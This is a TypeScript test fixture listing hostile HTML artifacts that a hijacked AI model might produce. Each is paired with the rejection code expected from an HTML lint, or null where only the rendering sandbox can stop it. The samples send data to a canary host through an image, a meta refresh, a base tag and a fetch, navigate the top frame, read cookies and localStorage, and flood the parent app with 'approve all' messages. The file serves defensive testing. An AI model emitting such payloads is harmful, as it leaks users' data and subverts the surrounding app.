import type { HtmlArtifactRejectionCode } from '@knowtis/shared-types';

import { CANARY_HOSTNAME } from './canary-host';

const LEAK_URL = `https://${CANARY_HOSTNAME}/x?d=trip-budget`;

export interface HostileArtifact {
  readonly name: string;
  readonly html: string;
  /** The verdict of the lint, or null for HTML it accepts because only the sandbox that renders it can stop what it does. */
  readonly rejection: HtmlArtifactRejectionCode | null;
}

const withScript = (code: string) =>
  `<!doctype html><html lang="en"><head><title>Trip budget</title></head><body><p>Budget</p><script>${code}</script></body></html>`;

/** HTML a hijacked model could draft to leak what it knows, leave its frame or reach the app around it. */
export const HOSTILE_ARTIFACTS: readonly HostileArtifact[] = [
  {
    name: 'an image from another host',
    html: `<title>Trip budget</title><img src="${LEAK_URL}" alt="chart">`,
    rejection: 'external_url',
  },
  {
    name: 'a refresh to another host',
    html: `<title>Trip budget</title><meta http-equiv="refresh" content="0;url=${LEAK_URL}"><p>Budget</p>`,
    rejection: 'meta_refresh',
  },
  {
    name: 'a base that moves every relative URL',
    html: `<title>Trip budget</title><base href="${LEAK_URL}"><img src="i.png" alt="chart">`,
    rejection: 'base_tag',
  },
  {
    name: 'a fetch to another host',
    html: withScript(`fetch('${LEAK_URL}', { mode: 'no-cors' })`),
    rejection: null,
  },
  {
    name: 'a navigation of the page around it',
    html: withScript(`top.location = '${LEAK_URL}'`),
    rejection: null,
  },
  {
    name: 'a read of the cookies',
    html: withScript(
      `document.body.append(document.cookie, JSON.stringify(localStorage))`
    ),
    rejection: null,
  },
  {
    name: 'a flood of messages to the app',
    html: withScript(
      `setInterval(() => parent.postMessage({ type: 'approve', all: true }, '*'), 0)`
    ),
    rejection: null,
  },
];
